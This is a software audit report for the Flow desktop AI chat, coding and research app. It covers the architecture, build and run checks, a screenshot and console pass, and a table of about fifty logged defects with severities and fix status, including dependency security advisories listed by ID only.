# AUDIT — Flow (CODE_CHAT), Phase 0

Audit of the code on branch `overhaul/production` against [docs/OVERHAUL_SPEC.md](docs/OVERHAUL_SPEC.md),
carried out 2026-10-02 on Windows 11 (x64), Python 3.14.6, Node.js 24.18.1. The app calls itself
**Flow 2.1.3**; the repository folder is CODE_CHAT and the GitHub repo is Orion-Studio.

Severity scale (from the spec): **P0** crash, data loss or security · **P1** broken feature · **P2** degraded
UX · **P3** polish. Every issue has an ID; `Status` is updated as phases land.

**Summary.**

- **The app works.** Every existing test passes (796 backend, 463 frontend), the packaged builds boot, and 272
  screen captures across four widths and two themes produced no console errors.
- **47 defects are logged.**
  - **3 P0:** known vulnerabilities in shipped dependencies, namely Electron, pypdf and urllib3.
  - **8 P1:** the README install path, failed runs saved as successes, lost partial answers, research
    citations without evidence, the missing bundled code graph, Markdown and shortcut defects.
  - **22 P2 and 14 P3:** mostly narrow-width layout, persistence and error-message quality.
  - **1 is already fixed** (stale API contracts).
- **Against the spec,** 5 of the 80 requirements are fully met, 59 are partial and 16 are missing (section 6).
  The largest missing pieces are the Anthropic provider, chat branching and attachments, the real terminal and
  per-hunk review, the WebGL code graph, and the orchestrated research pipeline.

**Status (2026-11-14).** 201 defects are logged (B-001 – B-201); B-184 – B-191 came from the owner's final review of 2026-11-08 (ADR-055 – ADR-058), B-192 – B-194 from the last verification, and B-195 – B-201 from the owner's use of the installed app on 2026-11-14. B-131 – B-136 were found while building the
owner's review of 2026-10-30 (ADR-040 – ADR-042), and B-137 – B-144 in its live runs with the owner's Tavily key,
on OpenRouter and on a local `qwen3.5:2b`. B-145 is a set of dependency advisories published since the last audit.
B-146 – B-150 were found reviewing the code map on a real repository (ADR-044), and B-151 – B-183 in the first
evaluation of the coding agent and in its plan (ADR-045 – ADR-054). All are fixed except:

- B-114 and B-145's Pillow, an accepted exception that no code path reaches, until fastembed allows Pillow 13.
- B-145's `minimatch`, an accepted exception in development tooling only, until that tooling moves to
  `minimatch` 11.

B-066 – B-082 came from a second review of the code itself
(2026-10-17), B-083 – B-090 were found while building the code map and the research features, B-091 – B-101
while making local inference fast and research work on it (ADR-036, ADR-038), B-102 – B-111 in the final
production review (2026-10-21 – 22), B-112 – B-118 in its last verification (2026-10-24), B-119 – B-127 in the owner's
review of the interface and the harness (2026-10-25), and B-128 – B-130 in re-reading that round's code before release. Every spec gap is implemented, except the MCP client (deferred,
ADR-005); items that need a live model or the owner's accounts are marked as such. The summary above is the
Phase 0 starting point, kept for comparison.

Contents: [1 Architecture map](#1-architecture-map) · [2 How to run](#2-how-to-run) ·
[3 Check results](#3-check-results) · [4 Screenshot and console pass](#4-screenshot-and-console-pass) ·
[5 Bugs](#5-bugs) · [6 Spec gaps](#6-spec-gaps) · [7 Graphify evaluation](#7-graphify-evaluation) ·
[8 Hardening results](#8-hardening-results-phase-8)

## 1. Architecture map

### Stack (confirmed from code and lockfiles)

| Layer | What it is | Where |
| ------------------ | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------- |
| Desktop shell | Electron 43.2.0, sandboxed renderer, context isolation, 7 hardened fuses, single instance | `desktop/electron/main.cjs`, `preload.cjs` |
| Renderer | React 18.3, Vite 8, TypeScript 5.9 (strict), Zustand 4.5, Tailwind 3 (layout only), Radix dialog/popover/tooltip, cmdk, react-resizable-panels, react-markdown + remark-gfm + rehype-sanitize, Shiki, CodeMirror 6, @tanstack/react-virtual | `frontend/src` |
| Backend | FastAPI on uvicorn, Python 3.14, httpx; REST `/api/v1`, WebSocket protocol v2 `/api/v2/ws`, `/health` | `backend/app` |
| Relational storage | SQLite (WAL): `code_chat.db` (sessions, messages, runs, approvals, artifacts, checkpoints, research, library) and `settings.db` (providers, workspaces, search profiles, settings) | `backend/app/memory/db.py`, `backend/app/settings/` |
| Vector memory | Embedded Qdrant + local FastEmbed (optional), conversation recall and document library | `backend/app/memory/vector.py`, `backend/app/rag/` |
| Code graph | External `graphify` CLI (graphifyy 0.9.31) run as a subprocess; graph.json parsed and projected for the UI | `backend/app/graph/` |
| Model providers | OpenRouter (SSE), Ollama (NDJSON), vLLM (OpenAI-compatible, external or managed) | `backend/app/llm/` |
| Search | Tavily, SearXNG, Perplexica, DuckDuckGo HTML fallback; SSRF-guarded page fetch, PDF via isolated pypdf | `backend/app/search/`, `backend/app/tools/research/` |
| Secrets | Windows Credential Manager (service `CODE_CHAT`); keyring elsewhere; profiles hold opaque references | `backend/app/settings/secrets.py` |
| Packaging | PyInstaller onedir backend + electron-builder (NSIS installer, portable exe; AppImage/deb on Linux) | `desktop/scripts/`, `desktop/electron-builder.yml`, `backend/flow-server.spec` |

### Entry points

- **Desktop:** `desktop/electron/main.cjs` spawns the backend (`python -m app.server` from `backend/.venv` in a
  checkout, the frozen `flow-server.exe` when packaged), waits for its `FLOW_READY {"port": n}`
  line, verifies authenticated REST and WebSocket transport, then loads `http://127.0.0.1:<port>/`.
- **Backend:** `backend/app/server.py` (loopback-only bind, prints the ready line) → `backend/app/main.py`
  (FastAPI app: `/health`, `/api/v1` router in `api_v1.py`, `/api/v2/ws` in `ws.py`, SPA catch-all serving
  `frontend/dist` or `FRONTEND_DIR` with a hashed CSP).
- **Renderer:** `frontend/src/main.tsx` → `App.tsx` (router in `app/navigation.tsx`; lazy routes for landing,
  mode homes, workbench, onboarding, settings drawer).

### Folder structure (top level)

```text
backend/    FastAPI app (app/), tests (tests/, live_tests/), scripts/, lockfiles, PyInstaller spec
frontend/   React app (src/components, src/store, src/styles, src/api), scripts/ (bundle check, API codegen)
desktop/    Electron main/preload, build scripts, electron-builder config, release/ (built artifacts, ignored)
e2e/        Playwright end-to-end harness and screenshot audit (added in Phase 0)
docs/       overhaul spec, history, decisions
.github/    Windows and Ubuntu build workflows
```

### Data flow per mode

All three modes share one path: Composer → `store/session.ts` → WebSocket `prompt` → `ws.py` run (one active
run per session, run and turn IDs, events persisted to `run_events` and replayed on reconnect) → agent loop
(`agent/loop.py`) → provider stream → tool calls through `tools/registry.py` (schema validation, capability
policy, approval gates) → terminal event → SQLite persistence → optional Qdrant upsert.

- **Chat:** general system prompt; tools only when vector memory exists (`search_documents`, `recall_memory`);
  attachments are pasted into the prompt as text (≤4 files, 12k characters each).
- **Code:** a workspace (folder registered in settings) is frozen into the session at creation with its
  permission and execution profile (`no_exec`, `trusted_host`, `docker`). Tools: `list_dir`, `read_file`,
  `write_file`, `edit_file`, `search_code`, `run_command`, `run_tests`, `plan`, `code_graph`. Writes are
  atomic and hash-checked; each write records a per-file checkpoint; side effects can require approval.
- **Research:** one tool-calling loop with `web_search`, `fetch_page`, `save_note`, `synthesize`, `plan`;
  sources, notes and citations persisted; report artifact exported as Markdown, HTML or PDF.

### How the model is called

`llm/registry.py` builds one of three adapters from the session's provider snapshot. Every adapter yields the
provider-neutral events in `llm/base.py` (`StreamTextDelta`, `StreamReasoningDelta`, `StreamRetry`,
`StreamDone`). Responses are bounded while they arrive (`http_limits.py`); content-coding is refused.

### State and data on disk

| Data | Location |
| -------------------------------------------- | ------------------------------------------------------------------------------------------------ |
| User data root (desktop) | `%APPDATA%\code-chat` (storage anchor) |
| Databases, vectors, models, audit log | `<userData>\data\` → `code_chat.db`, `settings.db`, `vectors\`, `models\fastembed\`, `audit.log` |
| Desktop log (includes backend stderr) | `<userData>\desktop.log`, 5 MB × 3 rotation |
| API keys | Windows Credential Manager, service `CODE_CHAT` |
| Code graph | **inside the user's workspace** at `graphify-out/` (see B-019) |
| Renderer preferences (theme, layout, drafts) | `localStorage` |

### Desktop vs web

Desktop-only product. The backend can serve the built renderer to a browser on loopback (used by tests and
development) but authentication relies on the Electron preload bridge handing over a per-launch token.

### Build and run

- Development: README steps (venv + `pip install -r requirements-dev.lock`, `npm ci` in frontend and desktop,
  `npm start` in desktop).
- Release: `npm run dist:win` in desktop: verify version → isolated `.release-venv` → frontend build with bundle
  budget (entry < 500 KiB, lazy chunk < 700 KiB) → PyInstaller backend → electron-builder → fuse check →
  checksums. `npm run smoke:packaged` / `smoke:portable` boot the artifacts.

## 2. How to run

Exact steps, followed from the README only, in a fresh clone of `overhaul/production` at a path containing
spaces (`…\scratchpad\clean run\Flow`):

| Step | Command | Result |
| ----------- | ------------------------------------------------------------------------------------------------ | ---------------------------------------------------------------------------------- |
| 2. Clone | `git clone https://github.com/GowthamScamp/open Friday-Studio.git` | **Fails — the URL is wrong (B-001).** Cloned the local branch instead. |
| 3. Backend | `python -m venv .venv` then `.\.venv\Scripts\python.exe -m pip install -r requirements-dev.lock` | OK: 17 s + 205 s |
| 4. Frontend | `npm ci` | OK: 47 s |
| 5. Desktop | `npm ci` | OK: 7 s (Electron 43 downloads its binary on first use, 7 s) |
| 6. Run | `cd desktop; npm start` | **Window shows `{"detail":"Not Found"}` (B-002):** nothing builds `frontend/dist`. |

Working sequence today: the README steps plus `npm --prefix frontend run build` before `npm start`.

## 3. Check results

Every check the CI workflows run, executed locally on 2026-10-02:

| Check | Result |
| -------------------------------------------------------------- | ------------------------------------------------------------------------------------------- |
| Release metadata (`verify-release-version`) | Pass — 2.1.3, all metadata agrees |
| `git diff --check`, LF-only tracked text | Pass — 0 CRLF files |
| Ruff 0.16.2 (`E9,F,B,ASYNC,RUF006`) on app, tests, live tests | Pass |
| `compileall`, `pip check` | Pass |
| Secret scan (`backend/scripts/check-secrets.py`) | Pass — 417 files |
| `npm ls --all` (frontend, desktop) | Pass |
| `node --check` on every Electron/script file | Pass |
| Backend tests `pytest -W error` | **796 passed, 4 skipped** (Windows symlink privilege) in 87.6 s |
| Frontend `tsc` | Pass (10 s) |
| Frontend vitest | **463 passed** in 54 files (58 s) |
| Frontend build + bundle budget | Pass — entry 127.9 KiB, largest lazy chunk (C++ grammar) 622.6 KiB |
| Generated API contracts fresh | **Failed** — `/health` description changed without regeneration (B-004, fixed in `355dc51`) |
| `npm audit` frontend | **Failed** — 1 high (build tooling, B-008) |
| `npm audit` desktop | **Failed** — 4 high, including the shipped Electron 43.2.0 (B-005) |
| `pip-audit` on `requirements-dev.lock` | **Failed** — pypdf 6.17.0 ×7, urllib3 2.7.0 ×3 (B-006, B-007) |
| Packaged and portable smoke tests (artifacts built 2026-09-27) | Pass — 9 s and 19 s |
| Type checker for Python | **None configured** (gap G-1.2) |
| Linter/formatter for TS, pre-commit hook | **None configured** (gap G-1.3) |
| End-to-end browser tests | **None existed**; Phase 0 adds `e2e/` (gap G-1.4) |
| CI | Workflows restored in `overhaul/production`; not run (requires a push) |

## 4. Screenshot and console pass

**How it was run.** `e2e/specs/audit-screens.spec.ts` (Playwright 1.63, Chromium 153) against the built
renderer served by the real backend, with the scripted model and stand-in search (see `e2e/README.md`). It
visits 34 screens at each of 360×740, 768×1024, 1280×800 and 1920×1080 in light and dark:

- the onboarding screen (before setup), the landing chooser, the three mode homes;
- a chat conversation with a rendered answer and its Library panel;
- a code conversation and each of its Plan, Files, Changes, Graph and Trace panels;
- a research conversation with its Sources and Report panels;
- all 13 settings sections, the command palette;
- a streaming reply, the stopped reply, an approval request and a provider error.

Screenshots: `qa-artifacts/before/<width>-<scheme>/` (not committed; regenerate with `npm run audit:screens`).
Console errors and warnings, page errors, failed requests and HTTP ≥ 400 responses were recorded per screen.

### Results

| Measure | Result |
| ------------------------------------------------------------------- | -------------------------------------------------------------------------------- |
| Captures | **272** (34 screens × 8 size/theme combinations); all 17 tests passed in 9.1 min |
| Screens that could not be reached | **0** |
| Console errors / warnings, page errors, failed requests, HTTP ≥ 400 | **0** across all 272 captures |
| Visual and behavioural defects | 15 logged from this pass: B-031 – B-047 (section 5) |

What the zero means: the production build was audited, as the user runs it. React's development-only
warnings (missing keys, effect misuse) are compiled out of that build, so a development-mode console pass is
part of the Phase 3 sweep (task 3.7) rather than claimed here.

Main themes from the screenshots:

- **Narrow widths (below the 820 px breakpoint).** The context panel covers the conversation and the composer,
  including Stop (B-033, B-034). The top bar, mode homes, approval footer and settings nav overflow or clip
  (B-035 – B-039).
- **Rendering.** Language-less fences collapse (B-011), thinking disappears on reopen (B-041), and errors show raw
  provider text with one card per retry (B-045).
- **Research.** The basis label is wrong after reopening (B-044), a citation can pass with no stored evidence
  (B-031), headings are dropped by extraction (B-032), and "verified citation links" means structurally valid,
  not checked (B-026).
- **Graph.** Clusters are named "Community N" (B-043), and the map is cramped at every width.

Getting the pass to run reliably needed three harness fixes, recorded here so the method can be repeated:

1. Each spec runs on its own.
2. Every action has a time limit.
3. The run holds a keep-awake request: one earlier attempt lost 25 minutes to Windows suspending mid-run,
   which Chromium reported as `ERR_NETWORK_IO_SUSPENDED`.

### Electron pass

`e2e/specs/electron-shell.spec.ts` launched the real desktop shell from the checkout with an isolated
user-data folder: the backend started and handed the renderer its token through the preload bridge; onboarding
against the scripted model, a provider connection test, a chat turn and **Collect diagnostics** all worked; and
the backend process was gone 3 s after the app quit. **Passed, with 0 console problems.** Screenshots in
`qa-artifacts/before/electron/`.

### Reproductions

`e2e/specs/audit-repros.spec.ts` runs each defect it names against the live app and asserts the behaviour seen
today. **All 5 passed**, confirming:

| Bug | Observed |
| ----- | ----------------------------------------------------------------------------------------------------- |
| B-009 | The failed run is stored as `status: completed`, `outcome: success`, `error_code: null`. |
| B-010 | After Stop, the stored assistant message is `"Turn stopped by the user."`; the streamed text is gone. |
| B-011 | One `.code-block` for two fences; the language-less fence is inline `code`. |
| B-012 | Ctrl+N with the composer focused leaves the URL unchanged. |
| B-019 | `graphify-out/graph.json` exists inside the workspace after a coding conversation starts. |

## 5. Bugs

`Verified` says how each was confirmed: **run** (reproduced in the running app, mostly by
`e2e/specs/audit-repros.spec.ts`), **tool** (a check or audit command) or **code** (read in the source, with
the place named).

| ID | Sev | Area | Defect | Repro / evidence | Verified | Status | Task |
| ----- | --- | ----------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------- | -------- | --------------------------------------------------------------------------------------------- | -------- |
| B-001 | P1 | Docs | README clone command points at `GowthamScamp/open Friday-Studio.git` (a space, wrong name); the repo is `Orion-Studio`. | README §2 | run | Fixed 2e95958 | 1.1 |
| B-002 | P1 | Install | Following the README exactly, `npm start` opens a window showing `{"detail":"Not Found"}`: the dev shell serves `frontend/dist`, which no step builds, while the README claims `npm start` builds the frontend. | Fresh clone → steps 3–5 → `cd desktop; npm start`. `desktop/electron/main.cjs` `frontendDir()` | run | Fixed 2e95958 | 1.1 |
| B-003 | P1 | Packaging | The packaged app has no code graph unless the user separately installs graphify on PATH: it is not in the backend lock, the PyInstaller spec or the bundled resources. | `backend/app/graph/runtime.py` `resolve_binary()` uses `shutil.which("graphify")` | code | Fixed (6.x: graphify replaced by the bundled tree-sitter index, ADR-029; packaged check in 8.4/9) | 6.1, 8.4 |
| B-004 | P2 | CI | Generated API contracts were stale (the `/health` description), failing the CI contract gate. | `npm --prefix frontend run generate:api` + `git diff` | tool | **Fixed** `355dc51` | — |
| B-005 | P0 | Security | Shipped Electron 43.2.0 has four high advisories (GHSA-gr2m-v5gq-v685, GHSA-j84w-jfhq-vhvj, GHSA-9qh4-3jw8-366w, GHSA-qmv3-fv6v-rmhq); fixed in 43.5.0. | `npm --prefix desktop audit` | tool | Fixed 7911758 | 1.0 |
| B-006 | P0 | Security | pypdf 6.17.0 has seven advisories (PYSEC-2026-4153 … 4160; fixed in 6.19.0) and parses untrusted PDFs from the web and the library. | `pip-audit -r backend/requirements-dev.lock` | tool | Fixed 7911758 | 1.0 |
| B-007 | P0 | Security | urllib3 2.7.0 has three advisories (PYSEC-2026-4175/4176/4177; fixed in 2.8.0); reachable through model downloads. | same | tool | Fixed 7911758 | 1.0 |
| B-008 | P2 | Security | Build-tool advisories: brace-expansion/minimatch via @redocly/openapi-core (frontend); brace-expansion, fast-uri, undici (desktop build chain). Not shipped. | `npm audit` | tool | Fixed 7911758 | 1.0 |
| B-009 | P1 | Runs | A provider failure is saved as a **completed** run and the specific provider error is flattened to the generic `run_error`. | Repro B-009: chat prompt "Please fail now." (scripted model answers HTTP 500), then `GET /api/v1/sessions/{id}/runs` | run | Fixed locally | 2.6 |
| B-010 | P1 | Streaming | Stopping a reply (or a mid-stream failure) throws away the text already streamed: the stored transcript and the model's next context get "Turn stopped by the user." instead. | Repro B-010: slow answer, stop after `word5`, read `GET /api/v1/sessions/{id}` history | run | Fixed locally | 2.6 |
| B-011 | P1 | Rendering | A fenced code block without a language tag renders as a one-line inline code chip: line breaks collapse and there is no Copy button. | Repro B-011. `frontend/src/components/MarkdownMessage.tsx` `pre`/`code` overrides | run | Fixed (4.2; verified: `audit-repros.spec.ts` B-011, production and development builds) | 4.2 |
| B-012 | P1 | Shortcuts | Ctrl+N does nothing while the composer has focus, which is most of the time. | Repro B-012. Workbench key handler returns early on `isEditableTarget` | run | Fixed (3.3; verified: `audit-repros.spec.ts` B-012, production and development builds) | 3.3 |
| B-013 | P3 | Docs | The README is tracked as `readme.md` while every reference says `README.md`; a fresh clone shows the lowercase name. | `git ls-files` | tool | Fixed 2e95958 | 1.1 |
| B-014 | P3 | Docs | README text is stale: "onboarding, then the Coding/Research workflow chooser" (there are three modes); says `npm start` builds the frontend. | README "Install and run locally" | code | Fixed 2e95958 | 1.1 |
| B-015 | P3 | Security | Responses other than the app shell carry no CSP, so the dev window logs Electron's "Insecure Content-Security-Policy" warning on a 404. | Clean-clone run (B-002) console | run | Locally fixed; handler/security/cleanup regressions and browser/Electron pass | 1.8 |
| B-016 | P2 | Settings | Closing Settings discards unsaved edits without a word — deliberately ("close without saving"), which conflicts with the spec's "changes save immediately". | Settings → Agent → change a limit → Esc → reopen: value reverted. `SettingsDrawer.tsx` (unmount on close, documented), `SettingsView.tsx` "Save changes" footer | code | Fixed (3.2; verified: `acceptance.spec.ts` "settings: a change saves as it is made" closes Settings inside the save delay and finds the value saved and still there after a reload) | 3.2 |
| B-017 | P2 | Trace | Tool-call duration is timed in the browser from when the card mounts, so it is wrong after the virtualized list remounts it and missing for history; the approval decision is not shown. | `ToolCallCard.tsx` `useRef(Date.now())` | code | Fixed (5.9; verified: `ToolCallCard.test.tsx` shows the server's duration and the decision in words) | 5.9 |
| B-018 | P2 | Context | The context meter shows 0 when a provider omits usage, because adapters always return an empty `Usage()` instead of falling back to the estimate. | `backend/app/agent/loop.py` `_run_turn` | code | Fixed (Phase 2 fallback; regression `test_missing_usage_falls_back_to_an_estimate` added in Phase 9) | 2.8 |
| B-019 | P2 | Graph | Opening a coding conversation writes `graphify-out/` into the user's repository, in every permission mode, and never adds it to `.gitignore`. | Repro B-019 | run | Fixed (6.x: index in `<DATA_DIR>/graphs/`; verified: `audit-repros.spec.ts` B-019) | 6.1 |
| B-020 | P2 | API | An unhandled exception in a REST handler returns a plain-text 500 with no JSON error envelope. | `backend/app/main.py` registers only the validation-error handler | code | Locally fixed; handler/security/cleanup regressions and browser/Electron pass | 1.8 |
| B-021 | P2 | Reliability | 18 `except Exception: pass` blocks swallow errors silently (e.g. `ws.py` lines 609, 629, 838, 1381, 1525, 1681, 1700, 2489; `api_v1.py` 196, 556). | grep | code | Locally fixed; handler/security/cleanup regressions and browser/Electron pass | 1.8 |
| B-022 | P2 | Privacy | Backend stderr is copied into `desktop.log` without redaction, and raw exception text reaches the UI (`fail_run(f"turn failed: {exc}")`). | `desktop/electron/main.cjs` `log()`, `backend/app/ws.py` | code | Locally fixed; 15 backend/five native regressions, 876 backend/463 frontend and Electron pass | 1.7 |
| B-023 | P2 | Usage | A run's stored usage is only the last model call's (not summed over tool rounds; reasoning tokens dropped), and the renderer discards the usage event. | `ws.py` `_last_usage`, `memory/db.py` `_finish_run_sync`, `store/session.ts` | code | Fixed (2.9; verified in Phase 9: `usage_totals` sums every call of a run, reasoning and cache tokens included; the renderer applies `usage_cumulative`) | 2.9 |
| B-024 | P2 | Performance | While streaming, the whole message's Markdown is re-parsed and its code re-highlighted every animation frame; long answers get progressively slower. | `Conversation.tsx`, `MarkdownMessage.tsx` | code | Fixed locally | 2.6 |
| B-025 | P2 | Research | HTML and PDF report exports drop Markdown tables, so the required Evidence table becomes raw pipes. | `backend/app/reports.py` | code | Fixed (7.9: one block parser renders tables in HTML/PDF/DOCX; tested) | 7.9 |
| B-026 | P2 | Research | Reports are stamped `citations_validated: true` without any check that an excerpt supports its claim, and every citation links to the first note of its source. | `ws.py` `_complete_run_inner` | code | Fixed (7.2: every cited claim checked against its excerpts; `citations_validated` only when the check ran) | 7.2 |
| B-027 | P3 | Theme | The compact theme toggle (sidebar, landing) flips light↔dark only; there is no way back to System from it. | `ThemeToggle` | code | Fixed (3.7; verified: `ThemeToggle.test.tsx` cycles light → dark → system and saves each) | 3.7 |
| B-028 | P3 | Efficiency | React Query's provider is mounted but nothing uses it; `/runs` is polled by both the session list (every 3 s) and the Task Center. | `app/AppProviders.tsx`, `SessionList.tsx`, `TaskCenter.tsx` | code | Fixed (3.7; verified in Phase 9: React Query removed, one `/runs` poller in `store/runs.ts`) | 3.7 |
| B-029 | P3 | Legal | The project has no LICENSE (and no `license` field in any package.json), which matters before distributing builds that bundle third-party code. | repo root | code | Fixed (2026-11-08, ADR-055): the owner's End User License Agreement is `LICENSE.txt`. Setup shows it before installing, it ships beside the app, Settings → About & license and first-run setup show it, and every package names it. | 8.4 |
| B-030 | P3 | Logs | The Python servers print `ConnectionResetError: [WinError 10054]` tracebacks whenever a client disconnects (Windows Proactor event loop); in the desktop app these land in `desktop.log`. | e2e server output | run | Locally fixed; exact callback filter, forwarding regression and browser/Electron pass | 1.9 |

Found while running the screenshot pass (section 4):

| ID | Sev | Area | Defect | Repro / evidence | Verified | Status | Task |
| ----- | --- | -------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | -------- | ------ | ---- |
| B-031 | P1 | Research | A research run completes as **success** with a cited report even though no evidence was stored: `save_note` was rejected, `synthesize` then failed with "no notes", and the model's report citing `[1]` was accepted. | Any run whose `save_note` calls are all rejected — observed in the audit's first seed run, where the excerpt quoted a heading the extractor drops (B-032); events from `GET /api/v1/runs/{id}/events` | run | Fixed (7.2: no evidence -> labelled model-knowledge answer, never a cited report; tested) | 7.2 |
| B-032 | P2 | Research | The HTML extractor drops headings: example.com's `<h1>Example Domain</h1>` is missing from the stored text, so an excerpt quoting a heading can never be cited. | `GET …/sources/{id}/documents` for example.com | run | Fixed (7.5: trafilatura main content keeps headings, plain fallback; tested) | 7.5 |
| B-033 | P2 | Layout | Below the 820 px breakpoint (360 and 768 px) the context panel covers the whole conversation and composer: Code and Research conversations open with it, and once opened it stays open across conversations — a run's error then shows only as a badge on the Trace tab. | `qa-artifacts/before/360-light/07-coding-conversation.png`, `13-research-conversation.png`, `44-error.png`, `768-light/07-coding-conversation.png` | run | Fixed (3.x; verified in Phase 9: `after-phase9/360-light/07-coding-conversation.png` opens on the conversation) | 3.7 |
| B-034 | P2 | Layout | Below the 820 px breakpoint an open side panel covers the composer, including Stop: a running reply cannot be stopped without first closing the panel. | `360-light/41-streaming.png`, `768-light/42-stopped.png` (Task Center still shows the run); the audit's Stop click timed out | run | Fixed (3.x; verified in Phase 9: Stop visible while streaming, `after-phase9/360-light/41-streaming.png`) | 3.7 |
| B-035 | P2 | Layout | At 360 px the top bar overflows the viewport: the palette hint is cut off at the right edge and the model chip truncates. | `360-light/05-chat-conversation.png`, `07-coding-conversation.png` | run | Fixed (Phase 9: the 3.x fix still clipped the palette and every action button at 360px; a container query now drops the switcher, badge, branch and key hint below 520px and the rest scrolls) | 3.7 |
| B-036 | P3 | Layout | At 360 px the floating Task Center button overlaps the Coding card's "Open" link on the landing screen. | `360-light/01-landing.png` | run | Fixed (3.7; verified: the screenshot matrix now fails when anything runs past the window edge, at all four widths in both themes) | 3.7 |
| B-037 | P2 | Settings | Below the 820 px breakpoint the settings section nav is a horizontal row cut off mid-word (2 of 13 sections visible at 360 px, 4½ at 768 px); the active section can be off-screen and nothing signals that the row scrolls. | `360-light/32-settings-audit.png`, `768-light/20-settings-providers.png` | run | Fixed (with B-056 in Phase 9; verified: `styles/media-order.test.ts` and `after-phase9/360-light/20-settings-providers.png`) | 3.2 |

| B-038 | P3 | Layout | At 360 px the approval dialog's footer overflows: the Reject button (which holds initial focus) is clipped at the dialog's left edge and "Approve this turn" wraps. | `360-light/43-approval.png` | run | Fixed (3.x; verified in Phase 9: footer wraps with Reject in view, `after-phase9/360-light/43-approval.png`) | 3.7 |

| B-039 | P2 | Layout | At 360 px the mode homes overflow horizontally: the Recent conversations header (select-all, search) and the suggestion rows run past the right edge. | `360-light/02-chat-home.png` | run | Fixed (3.7; verified: the screenshot matrix's overflow check, as B-036) | 3.7 |
| B-040 | P3 | Copy | The mode chooser is called "Workspaces" (the mode home's back link) and "Choose a workspace" (landing), while everywhere else a workspace is a code folder. | `360-light/01-landing.png`, `02-chat-home.png` | run | Fixed (3.1, and the 2026-10-13 review renamed the last two: the landing's mode grid was labelled "Flow workspaces" and its empty state said "Choose a workspace above"; verified: `WorkflowLanding.test.tsx`) | 3.1 |

| B-041 | P2 | Chat | Reasoning is shown live but never stored: reopening a conversation loses the thinking display, because `messages` has no place for it. | Seeded chat ("think it through") reopened: no thinking card (`768-light/05-chat-conversation.png`); `memory/db.py` messages schema | run + code | Fixed (4.3; verified: `test_chat_mode_store.py::test_kept_thinking_and_run_are_stored_with_the_answer`, and `session.test.ts` "brings back the kept thinking" on reopen) | 4.3 |

| B-042 | P3 | Copy | The conversation list says "1 messages". | `768-light/02-chat-home.png` | run | Fixed (3.7; verified in Phase 9: every list uses `plural()`) | 3.7 |

| B-043 | P3 | Graph | Code-only graph builds name every cluster "Community N", so the map's top level says nothing about the code; the two clusters of the demo graph are drawn in opposite corners. | `1280-light/11-coding-graph.png` | run | Fixed (6.2; verified: `test_codegraph.py::test_areas_are_named_after_their_dominant_folder`) | 6.2, 6.4 |

| B-044 | P2 | Research | Reopening a web-verified research conversation labels it "Model knowledge — Web verification is available for this run": the basis shown is the session's current capability, not what the run actually used. | `1280-light/13-research-conversation.png` (the run searched, fetched and saved a verified excerpt); `store/session.ts` defaults `researchBasis` to `model_knowledge` and only live events change it | run + code | Fixed (7.7; verified: `session.test.ts` "restores the basis the research run actually used") | 7.7 |

| B-045 | P2 | Errors | A provider failure shows the provider's raw text ("simulated upstream failure") with no explanation or next step, and each automatic retry adds its own card to the transcript ("Provider retry 1/3 … 3/3"). | `1280-light/44-error.png` | run | Fixed (1.8, 2.5; verified: `after-phase9/1280-light/44-error.png`: the retries share one status line, and the error says what to do next) | 1.8, 2.5 |

| B-046 | P3 | Settings | A search profile's health stays "Unknown" after successful use (only an explicit Test updates it), and the "No search service" explanation is cut off with an ellipsis even at 1920 px. | `1920-light/23-settings-research.png` | run | Fixed (7.4; verified: `test_search_observed.py`) | 3.7, 7.4 |

| B-047 | P3 | Shortcuts | The command palette shows the Ctrl+N hint beside "New code conversation" in every mode, but Ctrl+N starts a conversation in the _current_ mode. | `1920-dark/40-command-palette.png` (opened from a chat); `CommandPalette.tsx` line 103 vs `Workbench.tsx` line 217 | run + code | Fixed (3.3; verified: `CommandPalette.test.tsx` "renders the configured shortcut rather than a hardcoded one") | 3.3 |

Found during Phase 8 (accessibility and performance suites, packaging self-check):

| ID | Sev | Area | Defect | Repro / evidence | Verified | Status | Task |
| ----- | --- | -------- | ------ | ---------------- | -------- | ------ | ---- |
| B-048 | P1 | Chat | An imported conversation could be listed but never reopened: import created it with no provider binding, and the client only connects a conversation whose provider it can resolve, so it sat on "Restoring this conversation…". | `e2e/specs/performance.spec.ts` (200-message import); `test_an_imported_conversation_is_bound_like_a_new_one` | run | Fixed (Phase 8: import binds like a new conversation, `session_binding.py`) | 8.1 |
| B-049 | P1 | Graph | The code map threw `NotFoundGraphError` and replaced the side panel with its error state whenever the graph was rebuilt (e.g. after the agent wrote a file): the edge reducer read the previous graph, whose generated edge keys differ. | `e2e/specs/accessibility.spec.ts` (Graph tab after a write), console trace | run | Fixed (Phase 8: reducers read the renderer's current graph) | 8.2 |
| B-050 | P2 | A11y | Closing any dialog opened by a shortcut or store state (palette, shortcuts, settings, approval, confirm, conversation settings) left focus on `<body>`: Radix returns focus to a Trigger, and none of these has one. | keyboard walkthrough in `accessibility.spec.ts`; `returnFocus.test.tsx` | run | Fixed (Phase 8: `useReturnFocus`) | 8.2 |
| B-051 | P2 | A11y | Contrast below 4.5:1 across the app: `--text-faint` (3.1–4.0:1 in every theme, 4.4:1 on accent tints), light status colours, white text on dark-mode accent and danger fills, @codemirror/merge's Accept button, and message actions dimmed to 0.78. | axe `color-contrast`, 62 nodes on every screen | run | Fixed (Phase 8: token values recomputed per theme; filled controls on the 600 step; status ink) | 8.2 |
| B-052 | P3 | A11y | Unlabelled hidden file inputs and search-profile radios, `<dt>`/`<dd>` outside a `<dl>`, unnamed CodeMirror textboxes in diff review and canvas, and 19 px file-tree actions. | axe `label`, `dlitem`, `aria-input-field-name`, `target-size` | run | Fixed (Phase 8) | 8.2 |

Found during Phase 9 (fresh-clone boot, live provider runs, product rename):

| ID | Sev | Area | Defect | Repro / evidence | Verified | Status | Task |
| ----- | --- | -------- | ------ | ---------------- | -------- | ------ | ---- |
